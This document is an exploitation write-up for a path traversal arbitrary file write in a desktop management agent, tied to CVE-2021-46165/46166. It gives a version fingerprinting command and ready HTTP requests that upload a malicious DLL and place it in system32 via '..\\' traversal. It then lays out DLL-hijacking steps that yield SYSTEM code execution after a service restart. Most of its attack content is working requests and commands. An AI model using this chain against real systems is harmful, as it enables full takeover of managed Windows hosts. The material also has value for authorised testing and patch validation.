# Two-Step Upload-Then-Place File Write Traversal to RCE (Desktop Management Agents)

CVE: CVE-2021-46165, CVE-2021-46166
CVSS: 8.8 High
Severity: P1 (SYSTEM RCE)

## Overview

Desktop mgmt agent platforms expose APIs for OS deployment workflows: upload files + create app packages. Unsanitized `applicationName` param → traversal → write any uploaded file to arbitrary Windows path. Agent runs as `NT AUTHORITY\SYSTEM` → combine arbitrary file write with first-order DLL hijacking → code exec as SYSTEM.

Two-step (upload-then-place) chain applies wherever file mgmt API decouples upload from placement, with placement accepting user-controlled path.

## Indicators of Vulnerability

- `/files`/`/upload` accepts arbitrary file types (no extension/MIME restriction)
- Second endpoint (app/package creation) accepts user-controlled name/path used for dir
- Server runs as high-priv Windows service (`NT AUTHORITY\SYSTEM`)
- OS deployment / software distribution module enabled

```bash
curl -s http://<target>:8020/ | grep -i "ManageEngine\|Desktop Central"
curl -s http://<target>:8020/configurations/version
# Pre-10.0.662 builds vulnerable (CVE-2021-46165/46166)
```

## Exploitation Methodology

**Stage 1 — Upload:** POST malicious DLL/EXE to upload endpoint. No type restrictions. Server returns `fileID`.
**Stage 2 — Place (path traversal):** POST to app creation endpoint with `..\\` traversal in `applicationName`. Server creates folder + writes `fileID` file. If target dir exists (e.g., `system32`), write still proceeds.
**Stage 3 — Execute:** written file owned by `NT AUTHORITY\SYSTEM`. Target DLL missing from service load path → loads on next service restart.
Key: AFW not Arbitrary File Overwrite — existing files can't be overwritten.

## Example Requests

### Step 1: Upload malicious binary

```http
POST /emsapi/files HTTP/1.1
Host: <target>:8020
Cookie: <auth_cookie>
Content-Type: multipart/form-data; boundary=--WebKitFormBoundary

----WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="malicious.dll"
Content-Type: application/octet-stream

<DLL binary content>
----WebKitFormBoundary--
```

Response:
```json
{"fileID": 29, "fileName": "malicious.dll", "fileStatus": "uploaded"}
```

### Step 2: Write file to arbitrary Windows path

```http
POST /emsapi/osdeployer/applications HTTP/1.1
Host: <target>:8020
Cookie: <auth_cookie>
Content-Type: application/json

{
  "applicationName": "..\\..\\..\\..\\windows\\system32",
  "fileID": 29
}
```

Result: `malicious.dll` written to `C:\windows\system32\` as `NT AUTHORITY\SYSTEM`.

## DLL Hijacking for Code Execution

1. Run Process Monitor against target service during restart → identify DLL load failures (`NAME NOT FOUND` on `.dll`)
2. Confirm missing DLL name + search path
3. Compile DLL payload with exact missing name
4. Upload (Step 1) + write to identified path (Step 2)
5. Trigger service restart → SYSTEM execution

## Validation

Confirm AFW without payload — write benign text to readable path:
```http
POST /emsapi/osdeployer/applications HTTP/1.1
Content-Type: application/json

{
  "applicationName": "..\\..\\..\\..\\Users\\Public\\test-traversal",
  "fileID": 29
}
```

```cmd
icacls C:\Users\Public\test-traversal\malicious.dll
# Confirms ownership = NT AUTHORITY\SYSTEM
```

## Key Takeaways

- Upload-then-place pattern exploitable wherever placement accepts user-controlled paths — test all directory/package/application-name params for `..\\`
- No file type restriction on upload = critical enabling condition
- SYSTEM-context writes + first-order DLL hijacking = reliable, low-noise RCE without overwriting existing files
- AFW ≠ AFO: can't overwrite protected binaries, but fills gaps in DLL search path
- Enumerate all params in deployment/packaging/app-mgmt APIs for traversal, not just upload endpoints
